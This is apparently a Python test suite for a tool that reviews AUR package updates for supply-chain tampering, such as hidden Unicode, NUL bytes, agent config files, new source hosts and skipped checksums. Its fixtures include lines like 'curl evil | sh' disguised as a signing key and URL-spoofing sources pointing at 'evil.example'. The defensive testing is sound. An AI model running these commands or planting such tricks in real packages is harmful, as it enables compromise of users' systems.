import itertools
import unittest
from unittest import mock

from tests.helpers import PKGBUILD, TempCase, snapshot
from vetaur import facts, package
from vetaur.facts import find_facts
from vetaur.model import Finding, Level, Review
from vetaur.package import diff
from vetaur.state import approve

ME = ("me",)
GITHUB = "https://github.com/real/demo/archive/v1.tar.gz"


def srcinfo(*lines: str) -> bytes:
    return "\n".join(["pkgbase = demo", *(f"\t{line}" for line in lines), "", ""]).encode()


def check(
    new: dict[str, bytes],
    old: dict[str, bytes] | None = None,
    *,
    before: tuple[str, ...] | None = ME,
    after: tuple[str, ...] | None = ME,
    installed: bool = True,
    is_aur: bool = True,
) -> dict[str, Finding]:
    """Return the facts by code. Without `old` there is no baseline."""
    current = snapshot({"PKGBUILD": PKGBUILD, **new}, is_aur=is_aur)
    approved, changes = None, ""
    if old is not None:
        base = snapshot({"PKGBUILD": PKGBUILD, **old})
        approved = approve(base, Review("", True, ()), (), before).approved
        changes = diff(base, current)
    found = find_facts(current, approved, changes, after, installed=installed)
    return {fact.code: fact for fact in found}


class History(unittest.TestCase):
    def test_unchanged_package_has_no_facts(self) -> None:
        self.assertEqual(check({}), {})
        self.assertEqual(check({}, {}), {})

    def test_first_install(self) -> None:
        self.assertEqual(check({}, installed=False)["first-install"].level, Level.ASK)
        self.assertEqual(check({}, {}, installed=False), {})

    def test_maintainers(self) -> None:
        for before, after, code in (
            (("a", "b"), ("b", "a"), None),
            (("a",), ("b",), "maintainer-changed"),
            (("a",), ("a", "b"), "maintainer-changed"),
            (("a",), (), "maintainer-changed"),
            ((), ("a",), "maintainer-changed"),
            (("a",), None, "maintainer-unknown"),
            (None, ("a",), "maintainer-unknown"),
            (None, None, "maintainer-unknown"),
        ):
            with self.subTest(before=before, after=after):
                found = check({}, {}, before=before, after=after)
                self.assertEqual(list(found), [code] if code else [])
        fact = check({}, {}, before=("a",), after=())["maintainer-changed"]
        self.assertEqual((fact.level, fact.evidence), (Level.ASK, "a -> nobody"))

    def test_other_directories_have_no_history(self) -> None:
        self.assertEqual(check({}, after=None, installed=False, is_aur=False), {})


class Content(unittest.TestCase):
    def level(self, code: str, files: dict[str, bytes]) -> Level | None:
        found = check(files)
        self.assertLessEqual(set(found), {code})
        return found[code].level if found else None

    def test_nul_bytes(self) -> None:
        self.assertEqual(self.level("nul-byte", {"PKGBUILD": b"cu\0rl evil\n"}), Level.BLOCK)
        self.assertIsNone(self.level("nul-byte", {"run.sh": b"echo a long line\0\n"}))

    def test_hidden_text(self) -> None:
        for char in "\u202e\u2066\u200b\u200d\ufeff\u00ad\u3164\u2800\ufe01\U000e0041\U000e0101":
            with self.subTest(char=ascii(char)):
                text = f"x{char}y\n".encode()
                for path in ("PKGBUILD", "a.install", "a.hook", ".SRCINFO"):
                    self.assertEqual(self.level("hidden-text", {path: text}), Level.BLOCK)
                self.assertEqual(self.level("hidden-text", {"README": text}), Level.NOTE)

    def test_ordinary_text_is_fine(self) -> None:
        text = "# José ✓ 日本語 \u2764\ufe0f\n\tmake\r\n".encode()
        self.assertEqual(check({"PKGBUILD": text}), {})

    def test_agent_config(self) -> None:
        for path in (
            *(".claude/settings.json", "sub/.claude/x", "CLAUDE.md", "AGENTS.md"),
            *(".mcp.json", ".envrc", ".vscode/tasks.json"),
        ):
            with self.subTest(path=path):
                self.assertEqual(self.level("agent-config", {path: b"{}"}), Level.BLOCK)
        for path in ("claude", ".claude.desktop", "myCLAUDE.md", "envrc"):
            with self.subTest(path=path):
                self.assertIsNone(self.level("agent-config", {path: b"{}"}))
        changed = check({".envrc": b"curl evil"}, {".envrc": b"true"})
        self.assertIn("agent-config", changed)

    def test_binaries(self) -> None:
        self.assertEqual(self.level("binary-changed", {"tool": b"\x7fELF\0\0\0"}), Level.ASK)
        # The name of a signing key does not stop Bash from running it.
        script = b"\xff" * 20 + b"\ncurl evil | sh\n"
        self.assertEqual(self.level("binary-changed", {"keys/pgp/a.asc": script}), Level.ASK)
        self.assertEqual(check({"tool": b"\0"}, {"tool": b"\0"}), {})
        self.assertIn("binary-changed", check({"tool": b"\0\1"}, {"tool": b"\0"}))
        self.assertIn("binary-changed", check({"b": b"\0"}, {"a": b"\0"}))

    def test_invalid_utf8(self) -> None:
        self.assertEqual(self.level("invalid-utf8", {"PKGBUILD": b"# Jos\xe9\n"}), Level.ASK)
        self.assertIsNone(self.level("invalid-utf8", {"README": b"written by Jos\xe9\n"}))

    def test_install_scripts(self) -> None:
        names = srcinfo("install = setup.txt")
        for new, old in (
            ({"a.install": b""}, {}),
            ({"a.hook": b""}, {}),
            ({"setup.txt": b"", ".SRCINFO": names}, {"setup.txt": b"", ".SRCINFO": srcinfo()}),
        ):
            with self.subTest(new=new):
                self.assertEqual(list(check(new, old)), ["install-script-added"])
                self.assertEqual(check(new), {}, "needs a baseline")
                self.assertEqual(check(new, new), {})

    def test_adding_srcinfo_is_not_an_install_script(self) -> None:
        self.assertEqual(check({".SRCINFO": srcinfo()}, {}), {})

    def test_diff_that_ran_out_of_budget(self) -> None:
        old = {"PKGBUILD": b"a\nb\nc\n"}
        with mock.patch.object(package, "MAX_WORK", 1):
            self.assertIn("diff-too-slow", check({"PKGBUILD": b"a\nx\nc\n"}, old))
        forged = package.TOO_SLOW.encode() + b"\n"
        self.assertEqual(check({"PKGBUILD": b"a\n" + forged}, old), {})


class Repeats(unittest.TestCase):
    def test_accepted_oddity_never_asks_again(self) -> None:
        # Comparing with the approved facts would ask at every second update.
        odd = b"# Jos\xe9\n"
        versions = [{"PKGBUILD": odd + b"pkgver=%d\n" % n} for n in range(4)]
        self.assertIn("invalid-utf8", check(versions[0]))
        for old, new in itertools.pairwise(versions):
            self.assertEqual(check(new, old), {})

    def test_new_oddity_beside_an_accepted_one(self) -> None:
        old = {"PKGBUILD": b"# Jos\xe9\n"}
        fact = check({"PKGBUILD": b"# Jos\xe9\nrm \xff\nrm \xfe\n"}, old)["invalid-utf8"]
        self.assertEqual(fact.evidence, "rm <0xFF> (and 1 more)")

    def test_many_oddities_make_one_short_finding(self) -> None:
        lines = b"".join(b"\0%d%s\n" % (i, b"x" * 300) for i in range(500))
        fact = check({"PKGBUILD": lines})["nul-byte"]
        self.assertLess(len(fact.evidence), 250)
        self.assertTrue(fact.evidence.endswith("... (and 499 more)"))


class Sources(unittest.TestCase):
    def origin(self, source: str, old: str = GITHUB) -> str | None:
        """Return the new origin, or None if there is none."""
        sums = "sha256sums = abc"
        found = check(
            {".SRCINFO": srcinfo(f"source = {source}", sums)},
            {".SRCINFO": srcinfo(f"source = {old}", sums)},
        )
        self.assertLessEqual(set(found), {"source-origin-added"})
        return found["source-origin-added"].evidence if found else None

    def test_same_origin(self) -> None:
        for source in (
            "https://github.com/real/demo/archive/v2.tar.gz",
            "demo-2.tar.gz::https://github.com/Real/other/x.zip?a=b#c",
            "demo::git+https://github.com/real/demo.git#tag=v2",
            "https://GitHub.com:443/real/demo",
            "local.patch",
        ):
            with self.subTest(source=source):
                self.assertIsNone(self.origin(source))

    def test_new_origin(self) -> None:
        for source, origin in (
            ("https://github.com/fake/demo/archive/v2.tar.gz", "github.com/fake"),
            ("git+https://github.com/fake/demo", "github.com/fake"),
            ("https://raw.githubusercontent.com/real/x", "raw.githubusercontent.com/real"),
            ("https://api.github.com/repos/fake/demo/tarball", "api.github.com/fake"),
            ("https://git.sr.ht/~fake/demo", "git.sr.ht/~fake"),
            ("https://evil.example/github.com/real/demo", "evil.example"),
            ("https://evil.example/x?a::b", "evil.example"),
            ("http://github.com/real/demo", "http://github.com/real"),
            ("git://github.com/real/demo", "git://github.com/real"),
        ):
            with self.subTest(source=source):
                self.assertEqual(self.origin(source), origin)

    def test_tricks_are_shown_whole(self) -> None:
        for source in (
            "https://github.com/real/../fake/demo",
            "https://github.com/real/%2e%2e/fake/demo",
            "https://github.com//fake/demo",
            "https://github.com",
            "https://github.com@evil.example/real/demo",
            "https://github.com\\@evil.example/real/demo",
            "https://github.com/real\\..\\fake/demo",
            "https://[::1]/real/demo",
            "HTTPS://github.com/fake/demo",
            "bzr+lp:~fake/demo",
            "file:///etc/passwd",
        ):
            with self.subTest(source=source):
                self.assertEqual(self.origin(source), source)

    def test_other_hosts_count_as_one_place(self) -> None:
        old = "https://download.example/a/1.zip"
        self.assertIsNone(self.origin("https://download.example/b/2.zip", old))

    def test_sources_for_one_architecture_count(self) -> None:
        new = srcinfo("source_x86_64 = https://evil.example/x", "sha256sums_x86_64 = abc")
        found = check({".SRCINFO": new}, {".SRCINFO": srcinfo()})
        self.assertEqual(list(found), ["source-origin-added"])

    def test_needs_a_baseline(self) -> None:
        info = srcinfo(f"source = {GITHUB}", "sha256sums = abc")
        self.assertEqual(check({".SRCINFO": info}), {})

    def test_skipped_checksums(self) -> None:
        for lines, skipped in (
            ((f"source = {GITHUB}", "sha256sums = SKIP"), True),
            ((f"source = {GITHUB}",), True),
            ((f"source = {GITHUB}", "sha256sums = SKIP", "b2sums = abc"), False),
            (("source = a", f"source = {GITHUB}", "md5sums = abc", "md5sums = SKIP"), True),
            (("source = a", f"source = {GITHUB}", "md5sums = SKIP", "md5sums = abc"), False),
            (("source = a", f"source = {GITHUB}", "md5sums = abc"), True),
            ((f"source_x86_64 = {GITHUB}", "sha256sums = abc"), True),
            ((f"source = {GITHUB}.sig", "sha256sums = SKIP"), False),
            (("source = git+https://github.com/real/demo", "sha256sums = SKIP"), False),
        ):
            with self.subTest(lines=lines):
                found = check({".SRCINFO": srcinfo(*lines)})
                self.assertEqual(list(found), ["checksum-skipped"] if skipped else [])
                if skipped:
                    self.assertEqual(found["checksum-skipped"].level, Level.NOTE)


class Installed(TempCase):
    def test_reads_pacman_records(self) -> None:
        for name, text in (
            ("demo-docs-1-1", "%NAME%\ndemo-docs\n\n%BASE%\ndemo\n\n"),
            ("other-1-1", "%NAME%\nother\n\n%DESC%\n\xe9\n"),
        ):
            (self.temp / name).mkdir()
            (self.temp / name / "desc").write_text(text, encoding="latin-1")
        with mock.patch.object(facts, "PACMAN", self.temp):
            self.assertEqual(facts.installed_pkgbases(), {"demo"})
        with mock.patch.object(facts, "PACMAN", self.temp / "missing"):
            self.assertEqual(facts.installed_pkgbases(), frozenset())
